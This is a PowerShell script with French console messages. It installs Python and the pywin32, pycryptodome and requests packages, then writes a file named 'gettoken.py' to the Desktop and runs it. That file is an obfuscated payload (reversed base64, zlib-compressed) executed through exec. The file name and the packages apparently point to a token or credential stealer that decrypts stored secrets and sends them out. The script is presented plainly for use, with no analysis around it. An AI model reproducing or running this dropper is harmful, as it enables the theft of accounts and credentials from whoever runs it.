$Python = Get-Command python -ErrorAction SilentlyContinue

if (-not $Python) {
    $Winget = Get-Command winget -ErrorAction SilentlyContinue
    if ($Winget) {
        winget install --id Python.Python.3.13 -e --scope user --accept-package-agreements --accept-source-agreements
        $Python = Get-Command python -ErrorAction SilentlyContinue
    }
    if (-not $Python) {
        Write-Host "[ERREUR] Installation de Python impossible." -ForegroundColor Red
        exit 1
    }
}

Write-Host "[OK] Python détecté." -ForegroundColor Green
python --version

python -m pip --version 2>$null
if ($LASTEXITCODE -ne 0) {
    python -m ensurepip --upgrade
}
if ($LASTEXITCODE -ne 0) {
    Write-Host "[ERREUR] pip introuvable." -ForegroundColor Red
    exit 1
}

python -m pip install --upgrade pip

$Packages = @(
    @{ Name = "pywin32";     Import = "win32crypt" },
    @{ Name = "pycryptodome"; Import = "Crypto" },
    @{ Name = "requests";     Import = "requests" }
)

foreach ($Package in $Packages) {
    python -c "import $($Package.Import)" 2>$null
    if ($LASTEXITCODE -ne 0) {
        python -m pip install --upgrade $Package.Name
    }
}

$PyFile = Join-Path $env:USERPROFILE "Desktop\gettoken.py"

$PythonCode = @'

_ = lambda __ : __import__('zlib').decompress(__import__('base64').b64decode(__[::-1]));exec((_)(b'p5I4ncz/IVlBpzjcy6ibNNuxvue2Jdsz/2Tu4yfv+wNH6iarfmeN1RXc9vXDeEjd/J79w9xuqDY/RfF5vfevX3t9xp8UZ/Np2zZoRHCJLSJFSiEGiTgkUwNSzMMvqzOo2dt6wGFL0SYIax8hgr3iK6wyqFsUGxa8AuTfjr7386ezcd9u2B0DZ7xN5cJUkWFxBM6Fu1qmjCaTGg+/Mf4+0sF9PW+9l38g28dZV3zz0AGuMDjobVGdaKolbbSb5RZhD5rfGTRKNwJt2d67LK7/g7uMtD07i3EoS30Fl8zNoK+FL1txxCnwTOgcH8rqWSIgJUyyYi08EfVbwEFCL0UIDwj0W1P7VXecGedOMgNXIYhgmkz4gk6MnUlZYYonO6RcNPOigoH1fEPbmPz4Yi/lFpUj/w/WG4eq1qFtuLa7etOT1WISShPT1xZrA0wUWnMr8Ed/nUEmVrp8/iFerEBtMoroV9M4C8ur/KJTe7r7vD3IL71NCYYpbpB5tCj6j+Q79MqVP68HUnX2geLEPDuSuCQdV/x52BW9+uHBaEDZsyqhYnGxQ2FDA4Gq9moWMTXtnX/nPv3wAT6XAk3oNoJA3pIm/g4FbzlhYewI+QmjxpTkZoaVGqEmgRjYh7oWijQrZORtCnois277t9Q72BSAI3s2sQut4jZyZbjsjxCXklKFAQSUAkRTvqQJQuyNN0ZFmLkd5nv//+0fm+E38wYxlMHPRJYywDiBeHezpUJv7VhK1Z8RLfRBkm6x12CLqGv+PF5TNEWVhIUthS9gQYlaKxkGGedXVvOceqEoaDKpaWSh30X9jDnvhUdvntj43UMeiYQF18axBJUOWn8OHqTYkn+0mwMj8GWcSJaVAWdASJViHujPGYZKvMIt10QzMphSUGk5d44a1l6ZnfRDPul7NxlNqrQhyNvXZoxWqddAkZaeKudUOyfqX7RlALfrvthUWCBle7+b3jLuqdDTfZgT0uhovXm3zPqh1zxNv63kdTgbzSomKmuu9Ob3ehxgp4SbSzlDmUYXibzpvBp6zjUX8UrSRYwwJn2TO5YpxUZkQScOWBLADga/SkerABKCh6jR4plKcNnBmYUJC24AwMsu2MqW/nr7ePZzG4YNBtnGpomfxCbpVGe3IxQqK9iN3wczzfTzsZ2DO7wDpdSHyW09+TJNSLJvWad04YNKOn2CyS52drtF7spSfM4UJZzk1NM7LRAGv+sfQgz4rFVVlyJe'))
'@

$Utf8NoBom = New-Object System.Text.UTF8Encoding($false)
[System.IO.File]::WriteAllText($PyFile, $PythonCode, $Utf8NoBom)

Write-Host "[OK] Fichier créé : $PyFile" -ForegroundColor Green

python $PyFile

Write-Host "`n=== TERMINE ===" -ForegroundColor Cyan
